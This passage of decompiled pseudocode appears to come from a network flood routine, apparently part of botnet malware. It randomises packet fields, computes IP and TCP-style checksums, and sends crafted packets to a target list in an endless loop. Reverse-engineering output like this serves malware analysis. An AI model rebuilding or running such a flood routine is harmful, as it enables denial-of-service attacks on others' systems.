          if (uVar33 == 0) {
            uVar20 = local_3c ^ DAT_00086880;
            local_48 = DAT_0008687c ^ local_44 ^ (DAT_00086874 << 0x11 | local_3c >> 0xf);
            uVar26 = DAT_00086874 ^ DAT_00086884;
            local_38 = DAT_0008687c ^ local_44 ^ DAT_00086874;
            local_58 = uVar20 << 0xd | uVar26 >> 0x13;
            local_60 = uVar26 << 0xd | uVar20 >> 0x13;
            uVar20 = uVar20 ^ DAT_00086868;
            local_54 = DAT_00086878 ^ DAT_00086868 ^ local_3c << 0x11;
            uVar6 = DAT_00086880 + DAT_00086868 & 0xffff;
            local_3c = DAT_00086878 ^ DAT_00086868 ^ local_3c;
            local_44 = uVar26 ^ local_44;
          }
          else {
            local_38 = DAT_00086874;
            local_54 = DAT_00086878;
            local_48 = DAT_0008687c;
            uVar6 = uVar33;
            uVar20 = DAT_00086868;
            local_60 = DAT_00086880;
            local_58 = DAT_00086884;
          }
          uVar1 = FUN_0005d1a8(uVar6);
          *(undefined2 *)puVar23 = uVar1;
          uVar6 = uVar31;
          if (uVar31 == 0) {
            uVar32 = local_48 ^ local_44;
            local_48 = uVar32 ^ (local_38 << 0x11 | local_3c >> 0xf);
            uVar6 = local_38 ^ local_58;
            uVar35 = local_3c ^ local_60;
            local_44 = uVar6 ^ local_44;
            local_58 = uVar35 << 0xd | uVar6 >> 0x13;
            uVar26 = local_60 + uVar20;
            local_60 = uVar6 << 0xd | uVar35 >> 0x13;
            uVar6 = local_54 ^ uVar20;
            local_54 = uVar6 ^ local_3c << 0x11;
            local_3c = uVar6 ^ local_3c;
            local_38 = uVar32 ^ local_38;
            uVar6 = uVar26 & 0xffff;
            uVar20 = uVar35 ^ uVar20;
          }
          uVar1 = FUN_0005d1a8(uVar6);
          puVar4[0xb] = uVar1;
          *(uint *)(puVar4 + 0xe) = local_60 + uVar20 & 0xffff;
          puVar4[0x10] = puVar4[0x10] & 0xc00f | 0x1050;
          local_60 = local_3c ^ local_60;
          uVar35 = local_60 ^ uVar20;
          local_58 = local_38 ^ local_58;
          uVar27 = local_58 << 0xd | local_60 >> 0x13;
          *(uint *)(puVar4 + 0xc) = uVar27 + uVar35 & 0xffff;
          uVar6 = local_54 ^ uVar20 ^ local_3c;
          uVar27 = uVar6 ^ uVar27;
          uVar26 = local_48 ^ local_44 ^ local_38;
          uVar24 = uVar26 ^ (local_60 << 0xd | local_58 >> 0x13);
          uVar7 = uVar27 ^ uVar35;
          uVar21 = uVar24 << 0xd | uVar27 >> 0x13;
          puVar4[0x11] = (short)uVar21 + (short)uVar7;
          uVar32 = local_48 ^ local_44 ^ (local_38 << 0x11 | local_3c >> 0xf) ^ local_58 ^ local_44;
          uVar25 = uVar32 ^ uVar26;
          uVar37 = uVar25 ^ (uVar27 << 0xd | uVar24 >> 0x13);
          uVar35 = local_54 ^ uVar20 ^ local_3c << 0x11 ^ uVar35;
          uVar20 = uVar35 ^ uVar6;
          uVar21 = uVar20 ^ uVar21;
          uVar27 = uVar37 << 0xd | uVar21 >> 0x13;
          DAT_00086884 = uVar21 << 0xd | uVar37 >> 0x13;
          uVar24 = uVar24 ^ local_58 ^ local_44;
          uVar26 = uVar32 ^ (uVar26 << 0x11 | uVar6 >> 0xf) ^ uVar24;
          DAT_0008686c = uVar37 ^ uVar24;
          uVar21 = uVar21 ^ uVar7;
          DAT_0008687c = uVar26 ^ (uVar25 << 0x11 | uVar20 >> 0xf);
          uVar7 = uVar35 ^ uVar6 << 0x11 ^ uVar7;
          DAT_00086878 = uVar7 ^ uVar20 << 0x11;
          uVar7 = uVar7 ^ uVar20;
          uVar26 = uVar26 ^ uVar25;
          uVar20 = 0;
          uVar6 = uVar21;
          local_44 = DAT_00086878;
          local_3c = DAT_0008687c;
          local_38 = DAT_00086884;
          if (local_40 < 8) {
            DAT_00086868 = uVar21;
            DAT_00086870 = uVar7;
            DAT_00086874 = uVar26;
            DAT_00086880 = uVar27;
            local_58 = DAT_0008686c;
            if (local_40 != 0) {
LAB_0003e1ec:
              DAT_00086870 = DAT_00086878 ^ uVar21 ^ uVar7;
              DAT_00086878 = DAT_00086878 ^ uVar21 ^ uVar7 << 0x11;
              uVar6 = uVar7 ^ uVar27;
              DAT_0008687c = local_3c ^ local_58 ^ (uVar26 << 0x11 | uVar7 >> 0xf);
              DAT_00086874 = local_3c ^ local_58 ^ uVar26;
              uVar26 = uVar26 ^ local_38;
              DAT_0008686c = uVar26 ^ local_58;
              DAT_00086884 = uVar6 << 0xd | uVar26 >> 0x13;
              DAT_00086868 = uVar6 ^ uVar21;
              DAT_00086880 = uVar26 << 0xd | uVar6 >> 0x13;
              local_30 = uVar27 + uVar21;
              local_2c = local_38 + local_58 + (uint)CARRY4(uVar27,uVar21);
              FUN_00036ed0((int)puVar4 + uVar20 + 0x28,&local_30,local_40 - uVar20);
            }
          }
          else {
            do {
              piVar38 = (int *)((int)puVar4 + uVar20 + 0x28);
              *piVar38 = uVar27 + uVar6;
              piVar38[1] = local_38 + DAT_0008686c + (uint)CARRY4(uVar27,uVar6);
              local_3c = local_3c ^ DAT_0008686c;
              DAT_0008687c = local_3c ^ (uVar26 << 0x11 | uVar7 >> 0xf);
              uVar21 = uVar7 ^ uVar27;
              local_38 = uVar26 ^ local_38;
              DAT_00086884 = uVar21 << 0xd | local_38 >> 0x13;
              uVar27 = local_38 << 0xd | uVar21 >> 0x13;
              uVar21 = uVar21 ^ uVar6;
              DAT_0008686c = local_38 ^ DAT_0008686c;
              uVar32 = uVar20 + 0x10;
              uVar20 = uVar20 + 8;
              DAT_00086878 = local_44 ^ uVar6 ^ uVar7 << 0x11;
              uVar7 = local_44 ^ uVar6 ^ uVar7;
              uVar26 = local_3c ^ uVar26;
              uVar6 = uVar21;
              local_44 = DAT_00086878;
              local_3c = DAT_0008687c;
              local_38 = DAT_00086884;
            } while (uVar32 <= local_40);
            DAT_00086868 = uVar21;
            DAT_00086870 = uVar7;
            DAT_00086874 = uVar26;
            DAT_00086880 = uVar27;
            local_58 = DAT_0008686c;
            if (uVar20 < local_40) goto LAB_0003e1ec;
          }
          puVar4[5] = 0;
          iVar2 = FUN_0005d280(*puVar4);
          iVar8 = FUN_0005d280(puVar4[1]);
          iVar9 = FUN_0005d280(puVar4[2]);
          iVar10 = FUN_0005d280(puVar4[3]);
          iVar11 = FUN_0005d280(puVar4[4]);
          iVar12 = FUN_0005d280(puVar4[5]);
          iVar13 = FUN_0005d280(puVar4[6]);
          iVar14 = FUN_0005d280(puVar4[7]);
          iVar15 = FUN_0005d280(puVar4[8]);
          iVar16 = FUN_0005d280(puVar4[9]);
          uVar6 = iVar2 + iVar8 + iVar9 + iVar10 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 +
                  iVar16;
          if (0xffff < uVar6) {
            do {
              uVar6 = (uVar6 >> 0x10) + (uVar6 & 0xffff);
            } while (uVar6 >> 0x10 != 0);
          }
          auVar39 = ZEXT816(0);
          uVar20 = *(uint *)(puVar4 + 6);
          uVar26 = *(uint *)(puVar4 + 8);
          puVar4[0x12] = 0;
          puVar4[5] = ~(ushort)uVar6;
          puVar17 = puVar23;
          uVar6 = uVar34;
          do {
            uVar40 = *puVar17;
            puVar17 = puVar17 + 1;
            uVar6 = uVar6 - 4;
            auVar39 = VectorAdd(auVar39,uVar40,2,1);
          } while (uVar6 != 0);
          uVar40 = VectorAdd(auVar39._0_8_,auVar39._8_8_,4);
          iVar9 = (int)uVar40 + (int)((ulonglong)uVar40 >> 0x20);
          puVar29 = (ushort *)((int)puVar23 + uVar34 * 2);
          iVar8 = FUN_0005d1a8(local_40 + 0x14 & 0xffff);
          iVar2 = local_40 + 0x14 + uVar34 * -2;
          uVar6 = local_40 + uVar34 * -2 + 0x16;
          if (uVar3 != uVar34) {
            do {
              uVar32 = uVar6;
              puVar30 = puVar29 + 1;
              uVar6 = uVar32 - 2;
              iVar9 = iVar9 + (uint)*puVar29;
              puVar29 = puVar30;
            } while (3 < uVar6);
            iVar2 = uVar32 - 4;
          }
          if (iVar2 == 1) {
            iVar9 = iVar9 + (uint)(byte)*puVar29;
          }
          iVar2 = FUN_0005d1a8(*(undefined1 *)((int)puVar4 + 9));
          uVar6 = iVar8 + (uVar20 >> 0x10) + (uVar20 & 0xffff) + (uVar26 >> 0x10) +
                  (uVar26 & 0xffff) + iVar9 + iVar2;
          if (0xffff < uVar6) {
            do {
              uVar6 = (uVar6 >> 0x10) + (uVar6 & 0xffff);
            } while (uVar6 >> 0x10 != 0);
          }
          iVar2 = *(int *)(param_1 + 0xc);
          iVar36 = iVar36 + 1;
          puVar4[0x12] = ~(ushort)uVar6;
        } while (iVar36 < iVar2);
      }
      do {
        do {
        } while (iVar2 < 1);
        iVar36 = 0;
        iVar8 = 8;
        do {
          FUN_0005d31c(iVar19,*(undefined4 *)(iVar18 + iVar36 * 4),local_40 + 0x28,0x4000,
                       *(int *)(param_1 + 0x14) + iVar8,0x10);
          iVar2 = *(int *)(param_1 + 0xc);
          iVar36 = iVar36 + 1;
          iVar8 = iVar8 + 0x18;
        } while (iVar36 < iVar2);
      } while( true );
    }
    FUN_00062d9c(iVar19);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}

